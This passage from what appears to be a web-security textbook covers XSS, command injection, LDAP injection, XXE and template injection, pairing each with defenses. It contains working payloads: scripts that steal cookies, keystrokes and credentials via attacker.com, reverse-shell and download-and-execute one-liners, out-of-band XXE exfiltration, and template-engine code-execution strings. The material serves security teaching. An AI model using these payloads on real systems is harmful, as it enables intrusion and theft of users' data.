Victim clicks → code runs on trusted-bank.com → cookies stolen
Code runs in the trusted domain context → bypasses SameSite cookies
```

**Impact:** One victim per link, requires social engineering. But runs on legitimate domain origin.

---

### Type 2: Stored XSS

The payload is stored in the database and served to all subsequent visitors.

```
Stored XSS Flow:
                     Step 1: Attacker injects
              ┌─────────────────────────────────┐
              │  POST /comment                  │
              │  body: <script>                 │
              │    fetch('https://attacker.com/ │
              │    ?c='+document.cookie)        │
              │  </script>                      │
              └──────────────┬──────────────────┘
                             │
                             ▼
                    ┌────────────────┐
                    │   Database     │
                    │ stores payload │
                    └────────┬───────┘
                             │
                    Step 2: All visitors trigger it
               ┌─────────────┼─────────────┐
               ▼             ▼             ▼
         [User A]       [User B]       [User C]
         executes       executes       executes
               │             │             │
               └─────────────┴─────────────┘
                             │
                             ▼
                    Attacker collects all cookies
```

**High-impact stored XSS locations:**

```
Most Damaging Stored XSS Locations:
┌──────────────────────────────────────────────────────┐
│  Admin panels       ← admin users = elevated privs  │
│  User profiles      ← visited by many users         │
│  Comment sections   ← high traffic, persistent      │
│  Product reviews    ← e-commerce, cart access       │
│  Support tickets    ← staff open them → target staff│
│  Chat messages      ← real-time, immediate execution│
│  Log viewers        ← if admins view logs with XSS  │
└──────────────────────────────────────────────────────┘
```

One successful injection = many victims. Persists until removed. Can target high-privilege users.

---

### Type 3: DOM-Based XSS

The payload never reaches the server. Vulnerable JavaScript on the page reads data from a "source" and writes it to a "sink" without sanitization. Everything happens in the browser.

**Sources and Sinks:**

```
DOM XSS Sources (attacker-controlled data enters here):
┌────────────────────────────────────────────────────────┐
│  location.href          → full URL                    │
│  location.search        → ?query=string               │
│  location.hash          → #fragment (never sent to    │
│                            server — browser only!)    │
│  location.pathname      → /path/to/page               │
│  document.referrer      → previous page URL           │
│  window.name            → can persist across pages    │
│  localStorage/session   → attacker may control        │
│  postMessage data       → cross-origin messages       │
└────────────────────────────────────────────────────────┘

DOM XSS Sinks (where data gets interpreted as code):
┌────────────────────────────────────────────────────────┐
│  DANGEROUS:                                            │
│  innerHTML              → parses HTML + scripts       │
│  outerHTML              → parses HTML + scripts       │
│  document.write()       → writes to DOM               │
│  eval()                 → executes JS string          │
│  setTimeout(string)     → executes string as JS       │
│  setInterval(string)    → executes string as JS       │
│  location.href = input  → javascript: protocol        │
│  insertAdjacentHTML()   → parses HTML                 │
│                                                        │
│  SAFE alternatives:                                    │
│  textContent / innerText → treats as text only        │
└────────────────────────────────────────────────────────┘
```

**DOM XSS Example:**

```javascript
// Vulnerable page JavaScript:
var search = location.hash.substring(1);  // Reads URL hash
document.getElementById('results').innerHTML = 'Results for: ' + search;
// innerHTML treats value as HTML — parses and executes scripts!

// Attack URL:
// https://site.com/page#<img src=x onerror=alert(document.cookie)>

// The # part is NEVER sent to the server (hash is browser-only)
// Browser reads location.hash = '<img src=x onerror=alert(cookie)>'
// innerHTML sets that as HTML → image fails → onerror fires → XSS!
```

```
DOM XSS — Never Touches Server:

  Request: GET /page  (hash not in HTTP request — client only!)
                    ↓
           Server returns clean page.html
                    ↓
           Browser runs JavaScript on page
                    ↓
           JS reads location.hash → <img onerror=evil>
                    ↓
           JS writes to innerHTML → browser executes evil!
                    ↓
           Attacker gets data — server saw nothing suspicious
```

**Real-world DOM XSS patterns:**

```javascript
// Pattern 1: URL parameter to DOM
var name = new URLSearchParams(location.search).get('name');
document.getElementById('greeting').innerHTML = 'Hello, ' + name;
// Attack: /page?name=<script>alert(1)</script>

// Pattern 2: Hash-based routing to iframe src
function loadPage() {
    var page = location.hash.replace('#','');
    document.body.innerHTML = '<iframe src="' + page + '"></iframe>';
}
// Attack: /app#javascript:alert(1)

// Pattern 3: postMessage without origin check
window.addEventListener('message', function(e) {
    document.getElementById('content').innerHTML = e.data;
    // No e.origin check → any page can send malicious HTML
});
```

---

### XSS Payloads by Context

Where your injection lands in the HTML determines which payload works.

```
XSS Context Reference Table:
┌─────────────────────┬────────────────────────────────────────────────────┐
│  Context            │  Example + Effective Payloads                      │
├─────────────────────┼────────────────────────────────────────────────────┤
│  HTML body          │  <div>YOUR INPUT HERE</div>                        │
│                     │  <script>alert(1)</script>                         │
│                     │  <img src=x onerror=alert(1)>                      │
│                     │  <svg onload=alert(1)>                             │
│                     │  <details open ontoggle=alert(1)>                  │
├─────────────────────┼────────────────────────────────────────────────────┤
│  HTML attribute     │  <input value="YOUR INPUT">                        │
│  (double-quoted)    │  " onmouseover="alert(1)                           │
│                     │  " autofocus onfocus="alert(1)"                    │
├─────────────────────┼────────────────────────────────────────────────────┤
│  HTML attribute     │  <input value='YOUR INPUT'>                        │
│  (single-quoted)    │  ' onmouseover='alert(1)                           │
├─────────────────────┼────────────────────────────────────────────────────┤
│  Unquoted attribute │  <input value=YOUR_INPUT>                          │
│                     │  x onmouseover=alert(1)                            │
├─────────────────────┼────────────────────────────────────────────────────┤
│  JavaScript string  │  var x = 'YOUR INPUT';                             │
│  (single-quoted)    │  '; alert(1)//                                     │
├─────────────────────┼────────────────────────────────────────────────────┤
│  JavaScript string  │  var x = "YOUR INPUT";                             │
│  (double-quoted)    │  "; alert(1)//                                     │
├─────────────────────┼────────────────────────────────────────────────────┤
│  URL href/src       │  <a href="YOUR INPUT">                             │
│                     │  javascript:alert(1)                               │
│                     │  JaVaScRiPt:alert(1)  (case insensitive!)          │
├─────────────────────┼────────────────────────────────────────────────────┤
│  CSS context        │  <div style="YOUR INPUT">                          │
│                     │  expression(alert(1))  (IE only)                   │
├─────────────────────┼────────────────────────────────────────────────────┤
│  Template literals  │  var x = `YOUR INPUT`;                             │
│                     │  ${alert(1)}                                        │
└─────────────────────┴────────────────────────────────────────────────────┘
```

---

### XSS Attack Chains

#### Cookie Theft

```javascript
// Basic cookie exfiltration:
<script>
  new Image().src = 'https://attacker.com/steal?c=' +
                    encodeURIComponent(document.cookie);
</script>

// Attacker receives:
// GET /steal?c=PHPSESSID=abc123def456; user=admin; auth_token=xyz
// Session hijacked — attacker logs in as victim
```

#### Keylogger

```javascript
<script>
  var keys = '';
  document.addEventListener('keypress', function(e) {
    keys += e.key;
    if (keys.length % 20 === 0) {
      new Image().src = 'https://attacker.com/keys?k=' +
                        encodeURIComponent(keys);
      keys = '';
    }
  });
</script>
// Captures passwords typed while payload is active
```

#### Form Hijacking

```javascript
<script>
  document.querySelector('form[action="/login"]').addEventListener('submit', function(e) {
    var data = new FormData(e.target);
    fetch('https://attacker.com/creds', {
      method: 'POST',
      body: JSON.stringify({
        user: data.get('username'),
        pass: data.get('password')
      })
    });
    // Form still submits normally — victim does not notice
  });
</script>
```

#### Phishing Overlay

```javascript
<script>
  var overlay = document.createElement('div');
  overlay.innerHTML = `
    <div style="position:fixed;top:0;left:0;width:100%;height:100%;
                background:rgba(0,0,0,0.9);z-index:9999;display:flex;
                align-items:center;justify-content:center;">
      <div style="background:white;padding:40px;border-radius:8px;width:400px;">
        <h2>Session Expired</h2>
        <p>Please log in again to continue.</p>
        <input type="text" id="fu" placeholder="Username"
               style="width:100%;margin:10px 0;padding:8px;">
        <input type="password" id="fp" placeholder="Password"
               style="width:100%;margin:10px 0;padding:8px;">
        <button onclick="
          fetch('https://attacker.com/creds?u='+
                document.getElementById('fu').value+
                '&p='+document.getElementById('fp').value);
          this.closest('div').parentElement.remove();
        " style="width:100%;padding:10px;background:#0066cc;color:white;border:none;">
          Sign In
        </button>
      </div>
    </div>`;
  document.body.appendChild(overlay);
</script>
```

#### XSS to CSRF — Defeating CSRF Tokens

```javascript
// CSRF tokens protect cross-site form submissions.
// But XSS on the SAME site can read the CSRF token and use it:
<script>
  // Step 1: Fetch page containing CSRF token:
  fetch('/settings/email')
    .then(r => r.text())
    .then(html => {
      // Step 2: Extract token from HTML:
      var token = html.match(/name="csrf_token" value="([^"]+)"/)[1];

      // Step 3: Submit authenticated request with the stolen token:
      fetch('/settings/email', {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        body: 'csrf_token=' + token + '&email=attacker@evil.com'
      });
    });
</script>
// XSS defeats CSRF protection entirely when on the same origin
```

#### BeEF (Browser Exploitation Framework)

```javascript
// One-line hook loads full BeEF agent:
<script src="http://attacker.com:3000/hook.js"></script>

// Attacker dashboard capabilities:
// Take screenshots of victim browser
// Enumerate browser plugins and version
// Redirect to phishing pages
// Social engineering popups
// WebRTC-based IP discovery (reveals internal IP)
// Port scanning internal network
// Clipboard access
// Exploitation of browser vulnerabilities
```

---

### XSS Filter Bypass Techniques

#### Alternative Tags (when script is filtered)

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<iframe onload=alert(1)>
<marquee onstart=alert(1)>
```

#### Case Variation (filter is case-sensitive)

```html
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=X oNErRoR=alert(1)>
<sVg OnLoAd=alert(1)>
```

#### HTML Encoding (browser decodes before executing)

```html
<!-- Decimal entity encoding: -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<!-- Decodes to: onerror=alert(1) -->

<!-- Hex entity encoding: -->
<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>

<!-- Mixed encoded and plain: -->
<img src=x onerror=al&#x65;rt(1)>
```

#### JavaScript Variants (when alert is blocked)

```javascript
// Alternatives to alert():
confirm(1)
prompt(1)
console.log(1)

// Template literal call:
alert`1`
// Calls alert with ['1'] as tagged template — works in modern browsers

// eval with base64:
eval(atob('YWxlcnQoMSk='))
// atob('YWxlcnQoMSk=') → 'alert(1)' → eval executes it

// Function constructor:
[].constructor.constructor('alert(1)')()
```

#### Bypassing Null Byte / Comment Filters

```html
<!-- HTML comment inside tag name: -->
<scr<!---->ipt>alert(1)</scr<!---->ipt>

<!-- Newlines inside tag (valid HTML): -->
<img src=x
     onerror=alert(1)>

<!-- Tab characters between attributes: -->
<img	src=x	onerror=alert(1)>
```

#### Protocol Obfuscation

```html
<!-- Standard: -->
<a href="javascript:alert(1)">click</a>

<!-- Case variation: -->
<a href="JaVaScRiPt:alert(1)">click</a>

<!-- URL-encoded colon: -->
<a href="javascript%3Aalert(1)">click</a>

<!-- Whitespace before protocol (parsed by some browsers): -->
<a href="  javascript:alert(1)">click</a>

<!-- Newline in protocol (some parsers strip it): -->
<a href="java
script:alert(1)">click</a>
```

---

### XSS Defense — The Complete Strategy

#### 1. Output Encoding (Context-Aware)

The primary defense. Encode output based on where in the HTML it will appear.

```
HTML Entity Encoding Reference:
┌──────────────────────────────────────────────────┐
│  Character  │  HTML Entity  │  Why Encode?       │
├──────────────────────────────────────────────────┤
│  &          │  &amp;        │  Entity escape char│
│  <          │  &lt;         │  Start of tag      │
│  >          │  &gt;         │  End of tag        │
│  "          │  &quot;       │  End of attribute  │
│  '          │  &#x27;       │  End of attribute  │
│  /          │  &#x2F;       │  Tag close         │
└──────────────────────────────────────────────────┘
```

```python
# Python — Flask/Jinja2 auto-escapes in templates by default:
from markupsafe import escape

safe = escape(user_input)
# <script>alert(1)</script> → &lt;script&gt;alert(1)&lt;/script&gt;
# Rendered as text, not executed

import html
safe_attr = html.escape(user_input, quote=True)  # Also encodes " and '
```

```javascript
// JS — safe alternatives to innerHTML:

// DANGEROUS — parses HTML, executes scripts:
element.innerHTML = userInput;

// SAFE — treats as text, no HTML parsing:
element.textContent = userInput;

// URL protection — only allow safe protocols:
function safeHref(url) {
    if (/^https?:\/\//i.test(url)) return url;
    return '#';  // Block javascript: protocol
}
```

#### 2. DOMPurify — Sanitizing Rich HTML

```javascript
import DOMPurify from 'dompurify';

var dirty = '<p>Hello</p><script>alert(1)</script><b>world</b>';

// Sanitize — strips dangerous tags, keeps safe ones:
var clean = DOMPurify.sanitize(dirty);
// Result: '<p>Hello</p><b>world</b>'

// Safe to render:
element.innerHTML = clean;

// Strict allowlist mode:
var clean = DOMPurify.sanitize(dirty, {
    ALLOWED_TAGS: ['p', 'b', 'i', 'em', 'strong', 'a'],
    ALLOWED_ATTR: ['href']
});
```

#### 3. HttpOnly Cookie Flag

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

```python
# Flask:
response.set_cookie('session', value, httponly=True, secure=True, samesite='Strict')

# Django settings.py:
SESSION_COOKIE_HTTPONLY = True
SESSION_COOKIE_SECURE = True
SESSION_COOKIE_SAMESITE = 'Strict'
```

**Important:** HttpOnly prevents cookie theft via `document.cookie`. It does NOT prevent XSS execution itself. XSS can still perform actions as the user, capture keystrokes, manipulate the DOM, and more.

#### 4. Content Security Policy (CSP) with Nonces

```http
Content-Security-Policy:
  default-src 'none';
  script-src 'nonce-{RANDOM_PER_REQUEST}' 'strict-dynamic';
  style-src 'self' 'nonce-{RANDOM_PER_REQUEST}';
  img-src 'self' https:;
  connect-src 'self';
  base-uri 'self';
  form-action 'self';
```

```html
<!-- Legitimate script includes the nonce: -->
<script nonce="rAnd0mP3rRequ3st">
  doLegitimateWork();
</script>

<!-- Injected script has no nonce → browser blocks it: -->
<script>alert(1)</script>  <!-- BLOCKED -->
```

```
How CSP Nonces Defeat XSS:
┌─────────────────────────────────────────────────────────┐
│  Server generates random nonce per request: abc123xyz   │
│  Sends header: script-src 'nonce-abc123xyz'             │
│                                                         │
│  Legitimate script: <script nonce="abc123xyz">          │
│  → nonce matches → ALLOWED                              │
│                                                         │
│  Injected script: <script>steal(cookies)</script>       │
│  → no nonce → BLOCKED                                   │
│                                                         │
│  Attacker cannot guess nonce (new random per request)   │
└─────────────────────────────────────────────────────────┘
```

**Common CSP misconfigurations:**

```http
# WEAK — unsafe-inline defeats the entire purpose:
Content-Security-Policy: script-src 'self' 'unsafe-inline'
# Allows: <script>alert(1)</script>  ← CSP is useless

# WEAK — wildcard subdomains:
Content-Security-Policy: script-src *.trusted.com
# If attacker can place JS on any subdomain → bypass

# WEAK — data: URI:
Content-Security-Policy: script-src 'self' data:
# <script src="data:text/javascript,alert(1)"></script> → bypass
```

#### 5. X-XSS-Protection Header (Deprecated — Do Not Use)

```http
# Old header — avoid:
X-XSS-Protection: 1; mode=block

# Why deprecated:
# Chrome removed the XSS Auditor in Chrome 78+
# Firefox never implemented it
# It caused XSS vulnerabilities in some browsers (IE)
# It gave a false sense of security

# Correct modern approach:
X-XSS-Protection: 0          # Disable old auditor explicitly
Content-Security-Policy: ... # Use CSP instead
```

---

### XSS Defense Summary

```
XSS Defense in Depth:
┌──────────────────────────────────────────────────────────┐
│  Layer 1 — Output Encoding (PREVENT injection):          │
│  ├── HTML entity encode in HTML body context            │
│  ├── Attribute encoding in HTML attributes              │
│  ├── JavaScript encoding in JS string context           │
│  └── URL encoding in URL context                        │
│                                                          │
│  Layer 2 — Input Validation (REDUCE attack surface):     │
│  ├── Allowlist expected formats (email, phone, etc.)    │
│  └── Reject unexpected HTML when not needed             │
│                                                          │
│  Layer 3 — Sanitization (for rich HTML inputs):         │
│  ├── DOMPurify on client side                          │
│  └── Server-side sanitizer (bleach, sanitize-html)     │
│                                                          │
│  Layer 4 — CSP (LIMIT damage if injection occurs):      │
│  ├── Nonce-based CSP for inline scripts                │
│  └── Strict policy blocking unsafe-inline              │
│                                                          │
│  Layer 5 — Cookie Security (LIMIT XSS impact):          │
│  ├── HttpOnly → prevents cookie theft                  │
│  ├── Secure → HTTPS only                               │
│  └── SameSite=Strict → CSRF protection                 │
│                                                          │
│  Layer 6 — Monitoring (DETECT attacks):                  │
│  ├── CSP reporting (report-uri / report-to)            │
│  └── WAF with XSS detection rules                      │
└──────────────────────────────────────────────────────────┘
```

**XSS type comparison:**

```
┌──────────────────┬────────────────┬──────────────────┬────────────────────┐
│  Property        │  Reflected     │  Stored          │  DOM-Based         │
├──────────────────┼────────────────┼──────────────────┼────────────────────┤
│  Payload storage │  Not stored    │  Database        │  Not stored        │
│  Server sees it  │  Yes (request) │  Yes (on write)  │  No (hash only)    │
│  Victims per hit │  1 (per link)  │  Many            │  1 (per link)      │
│  Delivery method │  Phishing link │  Self-spreading  │  Phishing link     │
│  Detectability   │  Server logs   │  DB inspection   │  Hard (no logs)    │
│  Severity        │  Medium        │  High            │  Medium-High       │
│  Fixed by CSP    │  Yes           │  Yes             │  Partial           │
│  Fixed by encode │  Yes           │  Yes             │  Need safe sinks   │
└──────────────────┴────────────────┴──────────────────┴────────────────────┘
```


---

## 5.6 Other Injection Attacks

Injection vulnerabilities extend far beyond SQL. Any time user-controlled data is interpreted as a command or query by an underlying interpreter, injection is possible. This section covers command injection, LDAP injection, XML External Entity (XXE) injection, and Server-Side Template Injection (SSTI) — all of which can lead to full system compromise when exploited.

---

### 5.6.1 Command Injection

Command injection occurs when an application passes user-supplied data to a system shell. The shell interprets the attacker's input as commands, executing them with the privileges of the web server process.

#### Vulnerable Code Example (Python)

```python
import os

# DANGEROUS: user input passed directly to shell
def get_file_contents(filename):
    output = os.system(f"cat {filename}")
    return output

# If filename = "report.txt; rm -rf /", the shell runs:
# cat report.txt; rm -rf /
```

The danger is the implicit shell invocation. The string is handed to `/bin/sh -c`, which interprets metacharacters.

#### Shell Metacharacters

These characters have special meaning to the shell and enable injection:

```
;          Command separator: cmd1; cmd2 — runs cmd2 after cmd1
&&         AND: cmd1 && cmd2 — runs cmd2 only if cmd1 succeeds
||         OR: cmd1 || cmd2 — runs cmd2 only if cmd1 fails
|          Pipe: cmd1 | cmd2 — stdout of cmd1 → stdin of cmd2
`cmd`      Backtick: command substitution (runs cmd, inserts output)
$(cmd)     Dollar-paren: modern command substitution

         Newline: some parsers treat as command separator
```

#### Linux Exploitation Payloads

```bash
# Discovery (who am I, what OS, what's in /etc/passwd)
; id
; whoami
; cat /etc/passwd
; uname -a
; cat /etc/shadow     # if running as root
; ls -la /var/www/

# Network exfiltration
; curl http://attacker.com/exfil?data=$(whoami)
; wget -q -O- http://attacker.com/shell.sh | bash

# Reverse shell
; bash -i >& /dev/tcp/attacker.com/4444 0>&1
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

#### Windows Exploitation Payloads

```cmd
& dir C:& type C:\Windows\win.ini
& whoami
& net user
& cmd /c whoami /priv
& powershell -enc BASE64_ENCODED_PAYLOAD
& certutil -urlcache -f http://attacker.com/shell.exe C:\Temp\shell.exe && C:\Temp\shell.exe
```

#### Blind Command Injection (No Output)

Many applications discard the output of shell commands. The application may be vulnerable even when you see no response. Detect using out-of-band techniques:

```bash
# DNS callback — if you own attacker.com, check DNS logs
; nslookup $(whoami).attacker.com
; curl http://$(whoami).attacker.com/

# Time-based detection
; ping -c 10 127.0.0.1    # Linux: 10-second delay
; sleep 10                 # 10-second delay
& ping -n 10 127.0.0.1    # Windows: 10-second delay

# Burp Collaborator / interactsh
; curl https://UNIQUE-ID.oast.me/$(id|base64)
```

#### Attack Flow Diagram

```
  User Input
      |
      v
+------------------+
|   Web Application |
|   filename=       |
|   "report.txt;   |
|    id"            |
+------------------+
      |
      | os.system("cat report.txt; id")
      v
+------------------+
|   Shell (/bin/sh) |
|   Interprets ;   |
|   Runs both cmds |
+------------------+
      |
      |---> cat report.txt   (intended)
      |---> id               (injected)
      v
+------------------+
|   OS Kernel      |
|   uid=33(www-data)|
+------------------+
      |
      v
  Response to attacker
  contains command output
```

#### Defense: Prevention and Mitigation

**Primary defense: never pass user input to a shell.**

```python
import subprocess

# SAFE: list form — no shell involved, arguments are literal
def get_file_contents(filename):
    result = subprocess.run(
        ["cat", filename],      # list, not string
        capture_output=True,
        text=True,
        timeout=10
    )
    return result.stdout

# Also safe: use Python's file I/O directly
def get_file_contents_safe(filename):
    # Validate path to prevent traversal
    safe_path = os.path.realpath(filename)
    allowed_dir = "/var/app/files/"
    if not safe_path.startswith(allowed_dir):
        raise ValueError("Path traversal attempt")
    with open(safe_path) as f:
        return f.read()
```

**Input validation as defense-in-depth:**

```python
import re

def validate_filename(filename):
    # Whitelist: only alphanumeric, hyphen, underscore, dot
    if not re.match(r'^[a-zA-Z0-9._-]+$', filename):
        raise ValueError("Invalid filename")
    # Prevent path traversal
    if '..' in filename or '/' in filename:
        raise ValueError("Path traversal detected")
    return filename
```

**Operating system-level hardening:**
- Run application as least-privileged user (not root)
- Use seccomp, AppArmor, or SELinux to restrict syscalls
- Container isolation (no shell in production container)
- Web Application Firewall rules for common payloads

---

### 5.6.2 LDAP Injection

LDAP (Lightweight Directory Access Protocol) is used for authentication and directory services (Active Directory, OpenLDAP). Applications that construct LDAP queries from user input are vulnerable to injection.

#### Vulnerable LDAP Query

```
Application queries: (&(uid=USERNAME)(password=PASSWORD))

Normal login (username=alice, password=secret):
  (&(uid=alice)(password=secret))
  → returns alice's entry if password matches
```

#### Bypass Authentication

An attacker supplies crafted input to manipulate the filter logic:

```
Username: *)(|(uid=*
Password: anything

Query becomes:
  (&(uid=*)(|(uid=*)(password=anything))

Which simplifies to:
  (&(uid=*)(...always true...))
  → matches ALL users → logs in as first user found (often admin)
```

Other bypass examples:

```
Username: admin)(&)
Password: x

Query: (&(uid=admin)(&)(password=x))
→ (&) is always true → authentication bypassed for "admin"
```

#### LDAP Special Characters

These characters must be escaped when used in LDAP filters:

```
(   — open parenthesis
)   — close parenthesis
*   — wildcard (match any)
\   — escape character
NUL — null byte (0x00)
```

#### Defense

```python
import ldap3

def safe_ldap_login(username, password):
    # Escape special characters before use in filter
    escaped_username = ldap3.utils.conv.escape_filter_chars(username)
    
    # Parameterized search (some LDAP libraries support this)
    search_filter = f"(uid={escaped_username})"
    
    conn.search(
        search_base='dc=example,dc=com',
        search_filter=search_filter,
        attributes=['uid', 'cn', 'mail']
    )
```

Characters to escape (replace with `\XX` where XX is hex):

```
(   → 8
)   → 9
*   → a
\   → c
NUL →  
```

Use your LDAP library's built-in escaping — never roll your own.

---

### 5.6.3 XML External Entity (XXE) Injection

XXE injection exploits XML parsers that process external entity declarations. When an XML parser resolves external entities, an attacker can read local files, perform SSRF, or cause denial of service.

#### Basic XXE: Local File Read

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>
```

When the server parses this XML, `&xxe;` is replaced with the contents of `/etc/passwd`. The server's response then contains the file contents if they are reflected back.

Other file targets:

```xml
<!-- Linux system files -->
<!ENTITY xxe SYSTEM "file:///etc/shadow">
<!ENTITY xxe SYSTEM "file:///etc/hostname">
<!ENTITY xxe SYSTEM "file:///proc/self/environ">
<!ENTITY xxe SYSTEM "file:///var/www/html/config.php">

<!-- Windows files -->
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
<!ENTITY xxe SYSTEM "file:///C:/inetpub/wwwroot/web.config">
```

#### XXE for SSRF (Internal Network Access)

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

This causes the server to fetch the AWS Instance Metadata Service (IMDS) endpoint, potentially leaking IAM credentials. Replace the URL with any internal service:

```xml
<!ENTITY xxe SYSTEM "http://192.168.1.1/admin">
<!ENTITY xxe SYSTEM "http://localhost:8080/actuator/env">
<!ENTITY xxe SYSTEM "http://internal-api.corp.local/secrets">
```

#### Blind XXE: Out-of-Band Data Exfiltration

When the XML response doesn't reflect entity content, use out-of-band techniques:

**Step 1: Host a malicious DTD on attacker server** (`http://attacker.com/evil.dtd`):

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?data=%file;'>">
%wrap;
%send;
```

**Step 2: Trigger out-of-band DTD load in the XML payload:**

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root><data>test</data></root>
```

**Step 3: Watch your server logs** for HTTP requests containing the file contents.

**DNS callback (simpler confirmation):**

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://UNIQUE-ID.attacker.com/">]>
<foo>&xxe;</foo>
```

#### XXE in Unexpected Locations

XXE is not limited to obvious XML endpoints. XML parsers appear in:

| Context | How XXE Manifests |
|---|---|
| SOAP web services | Body contains XML with DOCTYPE |
| SVG image uploads | SVG is XML; server-side renderer parses it |
| Excel (.xlsx) files | Office Open XML format — ZIP containing XML files |
| DOCX/PPTX/ODT | Same XML-in-ZIP format |
| RSS/Atom feeds | Feed parsers often enabled by default |
| PDF with XMP metadata | Some PDF libraries parse embedded XML |
| SAML assertions | Authentication tokens are XML |

#### Defense by Language/Framework

**Java:**

```java
// Disable external entities in DocumentBuilderFactory
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
DocumentBuilder db = dbf.newDocumentBuilder();
```

**Python:**

```python
# Use defusedxml instead of stdlib xml.etree.ElementTree
# pip install defusedxml
import defusedxml.ElementTree as ET

# defusedxml raises DefusedXmlException on XXE attempts
tree = ET.parse(xml_file)   # Safe — entities disabled by default

# If using lxml:
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True)
tree = etree.fromstring(xml_content, parser)
```

**PHP:**

```php
// Disable entity loading globally (PHP < 8.0)
libxml_disable_entity_loader(true);

// In PHP 8.0+, external entity loading is disabled by default
// But explicitly set for clarity:
$doc = new DOMDocument();
$doc->resolveExternals = false;
$doc->substituteEntities = false;
$doc->load($xml_file);
```

**General principle:** Disable DTD processing entirely if you don't need it. If you do need DTD, disable external entity resolution specifically.

---

### 5.6.4 Server-Side Template Injection (SSTI)

Template engines allow developers to embed dynamic content in static templates. When user input is directly embedded into a template string (rather than passed as a safe context variable), the template engine interprets the input as template code, leading to arbitrary code execution.

#### Common Template Engines

| Engine | Language | Syntax |
|---|---|---|
| Jinja2 | Python | `{{ expr }}` `{% stmt %}` |
| Mako | Python | `${expr}` `<%  %>` |
| Twig | PHP | `{{ expr }}` `{% stmt %}` |
| Smarty | PHP | `{$var}` `{expr}` |
| Freemarker | Java | `${expr}` `<#directive>` |
| Velocity | Java | `$var` `#directive` |
| ERB | Ruby | `<%= expr %>` `<% stmt %>` |
| Pebble | Java | `{{ expr }}` `{% stmt %}` |
| Handlebars | JavaScript | `{{ expr }}` `{{{ unescaped }}}` |

#### Detection: Probe for Template Syntax

Inject mathematical expressions using each engine's syntax and observe the response:

```
Input: {{7*7}}      → if response contains "49"  → Jinja2 or Twig
Input: ${7*7}       → if response contains "49"  → Freemarker or Mako
Input: #{7*7}       → if response contains "49"  → Ruby/Pebble
Input: <%= 7*7 %>   → if response contains "49"  → ERB
Input: {7*7}        → if response contains "49"  → Smarty
```

#### Template Engine Identification Decision Tree

```
Inject: ${{<%[%'"}}%
Did the page error? → YES → Parser is strict, note error type
                   → NO  → All syntax consumed safely, try probes

Inject: {{7*7}}
  → Response contains 49? → YES
      Inject: {{7*'7'}}
        → Response: "7777777" → Twig (PHP)
        → Response: "49"      → Jinja2 (Python) — uses * on strings differently
  → Response does NOT contain 49?
      Inject: ${7*7}
        → Response contains 49? → YES → Freemarker or Mako
          → ${freeMarker}  
            → Freemarker error? → YES → Freemarker (Java)
            → NO → Mako (Python)
        → NO → Try ERB: <%= 7*7 %>
          → Response contains 49? → YES → ERB (Ruby)
          → NO → Handlebars: {{#with "7"}}{{this}}{{/with}} (no math) or others
```

#### Jinja2 RCE (Python)

```python
# Vulnerable Flask code
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/hello')
def hello():
    name = request.args.get('name', 'World')
    # DANGEROUS: user input injected into template string
    template = f"Hello, {name}!"
    return render_template_string(template)

# Attack: /hello?name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Jinja2 RCE Payload Variant 1** (using subclasses to reach os module):

```
{{ ''.__class__.__mro__[1].__subclasses__()[396]('id', shell=True, stdout=-1).communicate()[0].strip() }}
```

**Jinja2 RCE Payload Variant 2** (via config globals):

```
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

**Jinja2 RCE Payload Variant 3** (longer but more reliable gadget chain):

```
{% for x in ().__class__.__base__.__subclasses__() %}
{% if "warning" in x.__name__ %}
{{ x()._module.__builtins__['__import__']('os').popen('id').read() }}
{% endif %}
{% endfor %}
```

#### Freemarker RCE (Java)

```
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

# Or: read files
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("cat /etc/passwd")}
```

#### Twig RCE (PHP)

```
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

# Alternative via setHandler:
{{["id"]|filter("system")}}
{{["cat /etc/passwd"]|filter("passthru")}}
```

#### ERB RCE (Ruby)

```ruby
# Direct: backtick command execution
<%= `id` %>
<%= `cat /etc/passwd` %>

# Via system():
<%= system("id") %>

# Read file:
<%= File.read('/etc/passwd') %>
```

#### Defense

1. **Never pass user input to template strings.** Pass user data as template context variables, not as part of the template itself.

```python
# WRONG — user input in template string
template = f"Hello, {user_input}!"
render_template_string(template)

# CORRECT — user input as context variable
template = "Hello, {{ name }}!"
render_template_string(template, name=user_input)
# Jinja2 auto-escapes {{ name }} — cannot execute code
```

2. **Sandbox template engines.** Jinja2, Twig, and Freemarker support sandboxed environments that restrict available objects and methods.

```python
